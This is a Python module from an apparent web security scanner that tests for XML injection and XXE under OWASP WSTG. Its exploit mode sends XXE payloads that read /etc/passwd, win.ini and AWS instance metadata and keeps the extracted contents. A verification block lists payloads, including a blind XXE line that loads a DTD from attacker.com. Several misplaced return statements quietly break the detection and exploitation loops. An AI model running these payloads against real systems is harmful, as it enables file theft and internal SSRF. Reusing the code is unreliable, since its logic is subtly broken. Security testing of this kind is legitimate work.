# modules/inpv/inpv_07.py
"""
WSTG-INPV-07: Testing for XML Injection
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import asyncio
import xml.etree.ElementTree as ET
from typing import List, Dict, Optional
import urllib.parse
import re

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_07(BaseModule):
    """
    Module de test pour les injections XML
    Détecte les vulnérabilités dans les parseurs XML
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "XML Injection"
        self.wstg_id = "WSTG-INPV-07"
        self.description = "Test for XML injection and XPath injection vulnerabilities"

        # Payloads XML
        self.payloads = load_payloads('xml_injection.txt')

        # Signatures d'erreurs XML
        self.error_signatures = [
        'XML parse error',
        'XML Parsing Error',
        'org.xml.sax',
        'SAXParseException',
        'DOMException',
        'javax.xml',
        'com.sun.org.apache.xerces',
        'XMLReader',
        'XMLStreamException',
        'XPST0003',
        'XPST0017',
        'FORG0001',
        'XML document structures must start and end within the same entity',
        'xmlParseEntityRef',
        'error in processing xml declaration',
        'parser error',
        'well-formed',
        'not well-formed',
        'invalid XML'
        ]

        # Entités XML externes courantes
        self.external_entities = [
        ('file:///etc/passwd', 'root:x:0:0'),
        ('file:///c:/windows/win.ini', '[fonts]'),
        ('http://169.254.169.254/latest/meta-data/', 'instance-id')
        ]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des injections XML
        """
        self.logger.info(f" Scan XML Injection sur {self.target}")

        try:
            # 1. Trouver les endpoints XML
            endpoints = await self._find_xml_endpoints()
            self.logger.info(f" {len(endpoints)} endpoints XML trouvés")

            # 2. Tester chaque endpoint
            for endpoint in endpoints:
                await self._test_xml_endpoint(endpoint)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - XXE et extraction de fichiers
        """
        self.logger.info(f" Exploitation XML sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Tester XXE (XML External Entity)
            xxe_success, xxe_data = await self._test_xxe(vuln)

            if xxe_success:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 9.5
                vuln.xxe_vulnerable = True
                vuln.extracted_files = xxe_data
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_xml_endpoints(self) -> List[Dict]:
        """
        Trouve les endpoints qui acceptent du XML
        """
        endpoints = []

        # Endpoints communs
        xml_paths = [
        '/api/xml', '/xml', '/rss', '/soap', '/ws', '/webservice', '/import'
        ]

        async def check_xml_path(path):
            url = urllib.parse.urljoin(self.target, path)
            try:
                req_headers = {'Content-Type': 'application/xml'}
                test_xml = '<?xml version="1.0"?><test>value</test>'
                response, status, resp_headers = await asyncio.wait_for(
                    self.http.post(url, data=test_xml, headers=req_headers), timeout=5)
                if status != 404:
                    endpoints.append({'url': url, 'method': 'POST', 'type': 'xml'})
            except Exception:
                pass

        await asyncio.gather(*[check_xml_path(p) for p in xml_paths], return_exceptions=True)

        return endpoints

    async def _test_xml_endpoint(self, endpoint: Dict):
        """
        Teste un endpoint XML avec différents payloads
        """
        url = endpoint['url']

        for payload in self.payloads[:20]:
            try:
                req_headers = {'Content-Type': 'application/xml'}
                response, status, headers = await asyncio.wait_for(
                    self.http.post(url, data=payload, headers=req_headers), timeout=5)

                # Vérifier les erreurs XML
                if self._is_xml_error(response):
                    vuln = Vulnerability(
                    id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                    name="XML Injection",
                    description=f"Endpoint {url} is vulnerable to XML injection",
                    severity=Severity.HIGH,
                    cvss=7.5,
                    url=url,
                    payload=payload[:100],
                    evidence=self._extract_error(response),
                    solution=self._get_solution(),
                    references=[
                    "https://owasp.org/www-community/attacks/XML_Injection",
                    "https://portswigger.net/web-security/xxe"
                    ]
                    )
                    self.vulnerabilities.append(vuln)
                    break

            except Exception as e:
                continue

    def _is_xml_error(self, response: str) -> bool:
        """
        Vérifie si la réponse contient une erreur XML
        """
        response_lower = response.lower()
        for signature in self.error_signatures:
            if signature.lower() in response_lower:
                return True
                return False

    async def _test_xxe(self, vuln: Vulnerability) -> tuple:
        """
        Teste les vulnérabilités XXE (XML External Entity)
        """
        url = vuln.url
        extracted_data = {}

        # Construire un payload XXE pour chaque fichier
        for entity_name, (file_path, signature) in enumerate(self.external_entities):
            entity_name = f"xxe_{entity_name}"

            xxe_payload = f'''<?xml version="1.0" encoding="UTF-8"?>
            <!DOCTYPE foo [
            <!ELEMENT foo ANY>
            <!ENTITY {entity_name} SYSTEM "{file_path}">
            ]>
            <foo>&{entity_name};</foo>'''

            try:
                headers = {'Content-Type': 'application/xml'}
                response, status, headers = await self.http.post(
                url,
                data=xxe_payload,
                headers=headers
                )

                # Vérifier si le fichier a été inclus
                if signature in response:
                    extracted_data[file_path] = response[:500]

            except Exception as e:
                continue

            return (len(extracted_data) > 0, extracted_data)

    def _extract_error(self, response: str) -> str:
        """
        Extrait le message d'erreur XML
        """
        for signature in self.error_signatures:
            if signature in response:
                lines = response.split('\n')
                for line in lines:
                    if signature in line:
                        return line.strip()[:200]
                        return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': "Vérification manuelle XML Injection / XXE",
        'steps': [
        f"1. Utilisez Burp Suite pour capturer une requête XML",
        f"2. Envoyez-la à Repeater",
        "3. Testez des entités simples: <!DOCTYPE foo [<!ENTITY test 'test'>]><foo>&test;</foo>",
        "4. Testez XXE: <!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><foo>&xxe;</foo>",
        "5. Si le fichier apparaît, XXE est confirmé",
        "6. Testez aussi: file:///c:/windows/win.ini (Windows)"
        ],
        'xxe_payloads': '''
        # Lecture de fichier (Linux)
        <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
        <foo>&xxe;</foo>

        # Lecture de fichier (Windows)
        <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
        <foo>&xxe;</foo>

        # SSRF (metadata AWS)
        <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
        <foo>&xxe;</foo>

        # Blind XXE (exfiltration)
        <!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/xxe.dtd"> %xxe;]>
        <foo>test</foo>
        ''',
        'tools': [
        "Burp Suite Scanner",
        "XXEInjector",
        "xxexploiter"
        ],
        'risk': "Lecture de fichiers, SSRF, RCE via PHP wrappers",
        'impact': "Exfiltration de données, attaques internes, déni de service"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les injections XML et XXE:

        1. Désactiver les entités externes:
        - PHP: libxml_disable_entity_loader(true)
        - Java: factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)
        - Python: from lxml import etree; parser = etree.XMLParser(resolve_entities=False)
        - .NET: XmlReaderSettings settings = new XmlReaderSettings(); settings.DtdProcessing = DtdProcessing.Prohibit;

        2. Validation des entrées:
        - Utiliser des listes blanches pour les caractères autorisés
        - Valider le format XML avec un schéma
        - Rejeter les DOCTYPE

        3. Parseurs sécurisés:
        - Utiliser des parseurs JSON au lieu de XML quand possible
        - Bibliothèques avec protection XXE intégrée

        4. Filtres WAF:
        - Bloquer les DOCTYPE
        - Bloquer les entités SYSTEM

        5. Principe du moindre privilège:
        - L'application ne doit pas avoir accès aux fichiers sensibles
        - Chroot ou conteneurisation

        6. Tests:
        - Scanner régulièrement pour XXE
        - Tests manuels avec différents payloads
        """